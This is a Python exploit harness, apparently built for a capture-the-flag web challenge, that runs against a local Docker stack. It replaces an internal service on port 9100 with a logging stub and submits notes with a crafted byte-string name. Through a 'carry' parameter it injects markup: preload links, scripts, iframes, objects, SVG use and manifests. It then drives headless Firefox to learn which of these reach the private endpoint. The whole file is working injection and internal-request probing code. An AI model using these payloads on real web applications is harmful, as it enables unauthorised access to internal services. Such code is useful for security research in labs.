#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shlex
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"
LOG_PATH = "/tmp/codex46_private_hits.log"
PRIVATE_URL = "http://127.0.0.1:9100/archive/receipt"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def install_private_service() -> None:
    pre = docker_exec(
        "grep -q '/marker/' /opt/private_service/service.py && "
        "python3 - <<'PY'\n"
        "import socket\n"
        "s=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\n"
        "PY",
        timeout=3,
    )
    if pre.returncode == 0:
        return
    service = r"""from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
LOG = Path("/tmp/codex46_private_hits.log")
MARKER = Path("/tmp/codex46_marker")
KIND = Path("/tmp/codex46_kind")
def body_for(kind, marker):
    same = f"http://127.0.0.1:9100/marker/{marker}"
    if kind == "css":
        return b"text/css", f"@import url('{same}'); body{{background:url('{same}-bg')}}".encode()
    if kind == "html":
        return b"text/html", f"<!doctype html><img src='{same}'>".encode()
    if kind == "svg":
        return b"image/svg+xml", f"<svg xmlns='http://www.w3.org/2000/svg'><image href='{same}' width='10' height='10'/></svg>".encode()
    if kind == "js":
        return b"application/javascript", f"fetch('{same}',{{mode:'no-cors'}})".encode()
    if kind == "manifest":
        return b"application/manifest+json", ('{"name":"x","icons":[{"src":"' + same + '","sizes":"1x1","type":"image/png"}]}').encode()
    return b"text/plain", b"NHNC{codex46_plain_marker}"
class H(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args): pass
    def do_GET(self):
        with LOG.open("a") as f:
            f.write(f"{self.command} {self.path} Origin={self.headers.get('Origin','')} Dest={self.headers.get('Sec-Fetch-Dest','')} Mode={self.headers.get('Sec-Fetch-Mode','')}\n")
        marker = MARKER.read_text().strip() if MARKER.exists() else "codex46-missing"
        kind = KIND.read_text().strip() if KIND.exists() else "plain"
        ctype, body = body_for(kind, marker)
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*"))
        self.send_header("Content-Type", ctype.decode())
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)
ThreadingHTTPServer(("127.0.0.1", 9100), H).serve_forever()
"""
    cmd = (
        "cat > /opt/private_service/service.py <<'EOF_C46'\n"
        + service
        + "\nEOF_C46\n"
        f": > {shlex.quote(LOG_PATH)}\n"
        "python3 - <<'PY'\n"
        "import os, signal\n"
        "for pid in os.listdir('/proc'):\n"
        "    if not pid.isdigit() or int(pid) == os.getpid():\n"
        "        continue\n"
        "    try:\n"
        "        cmd = open(f'/proc/{pid}/cmdline', 'rb').read().replace(b'\\0', b' ')\n"
        "    except OSError:\n"
        "        continue\n"
        "    if b'python3 /opt/private_service/service.py' in cmd:\n"
        "        os.kill(int(pid), signal.SIGTERM)\n"
        "PY\n"
        "for i in $(seq 1 25); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.1); s.connect(('127.0.0.1',9100))\" >/dev/null 2>&1 || break; sleep 0.1; done\n"
        "nohup python3 /opt/private_service/service.py >/tmp/codex46_private.out 2>/tmp/codex46_private.err &\n"
        "for i in $(seq 1 50); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.2); s.connect(('127.0.0.1',9100)); s.close()\" && exit 0 || true; sleep 0.2; done\n"
        "cat /tmp/codex46_private.err 2>/dev/null || true\n"
        "exit 1\n"
    )
    p = docker_exec(cmd, timeout=15)
    if p.returncode == 0:
        return
    for _ in range(20):
        check = docker_exec("python3 - <<'PY'\nimport socket\ns=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\nPY", timeout=3)
        if check.returncode == 0:
            return
        time.sleep(0.2)
    raise RuntimeError(f"private service install failed stdout={p.stdout!r} stderr={p.stderr!r}")


def set_kind_marker(kind: str, marker: str) -> None:
    docker_exec(f"printf %s {shlex.quote(kind)} > /tmp/codex46_kind; printf %s {shlex.quote(marker)} > /tmp/codex46_marker; : > {shlex.quote(LOG_PATH)}", timeout=3)


def private_hits() -> list[str]:
    p = docker_exec(f"cat {shlex.quote(LOG_PATH)} || true", timeout=3)
    return [line for line in p.stdout.splitlines() if line.strip()]


def apache_hits(marker: str) -> list[str]:
    p = docker_exec(f"tail -c 300000 /var/log/apache2/access.log 2>/dev/null | grep -a {shlex.quote(marker)} || true", timeout=5)
    return [line for line in p.stdout.splitlines() if marker in line]


def drop_body(slot: str) -> str:
    status, _, body = req("/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    if status != 200:
        return ""
    return body.decode("utf-8", "replace")


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_note(markup: str, slot: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=" + urllib.parse.quote(slot).encode(),
    ])
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {slot}: {status} {loc!r} {body_bytes[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def run_firefox(path: str, timeout: int = 6) -> str:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex46-preload.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex46_preload.png {shlex.quote(url)} \
  >/tmp/codex46_preload.out 2>/tmp/codex46_preload.err || true
sleep 0.6
cat /tmp/codex46_preload.out /tmp/codex46_preload.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 7)
    return (p.stdout + p.stderr)[-1000:]


def case_markup(consumer: str) -> tuple[str, str]:
    preload = f'<link rel="preload" as="fetch" href="{PRIVATE_URL}" crossorigin>'
    if consumer == "stylesheet":
        return "css", preload + f'<link rel="stylesheet" href="{PRIVATE_URL}">'
    if consumer == "script":
        return "js", preload + f'<script src="{PRIVATE_URL}"></script>'
    if consumer == "iframe":
        return "html", preload + f'<iframe src="{PRIVATE_URL}"></iframe>'
    if consumer == "img":
        return "svg", preload + f'<img src="{PRIVATE_URL}">'
    if consumer == "object":
        return "html", preload + f'<object data="{PRIVATE_URL}"></object>'
    if consumer == "svg-use":
        return "svg", preload + f'<svg><use href="{PRIVATE_URL}#x"></use></svg>'
    if consumer == "manifest":
        return "manifest", preload + f'<link rel="manifest" href="{PRIVATE_URL}">'
    raise ValueError(consumer)


def main() -> int:
    ensure_stack()
    install_private_service()
    results = []
    for consumer in ["stylesheet", "script", "iframe", "img", "object", "svg-use", "manifest"]:
        marker = "codex46-" + consumer
        kind, markup = case_markup(consumer)
        set_kind_marker(kind, marker)
        loc = create_raw_note(markup, marker)
        ff_tail = run_firefox(loc)
        results.append({
            "consumer": consumer,
            "private_kind": kind,
            "location": loc,
            "private_hits": private_hits(),
            "firefox_tail": ff_tail,
        })
    report = {
        "base": BASE,
        "private_url": PRIVATE_URL,
        "results": results,
        "body_side_effect_consumers": [
            r["consumer"] for r in results
            if any("/marker/" in hit for hit in r["private_hits"])
        ],
    }
    (ROOT / "46_private_preload_consumer_confusion.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# private preload consumer confusion", f"base={BASE}"]
    for row in results:
        lines.append(
            f"{row['consumer']}: private_hits={row['private_hits']} "
            f"marker_hits={sum('/marker/' in hit for hit in row['private_hits'])}"
        )
    lines.append("body_side_effect_consumers=" + json.dumps(report["body_side_effect_consumers"]))
    (ROOT / "46_private_preload_consumer_confusion.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
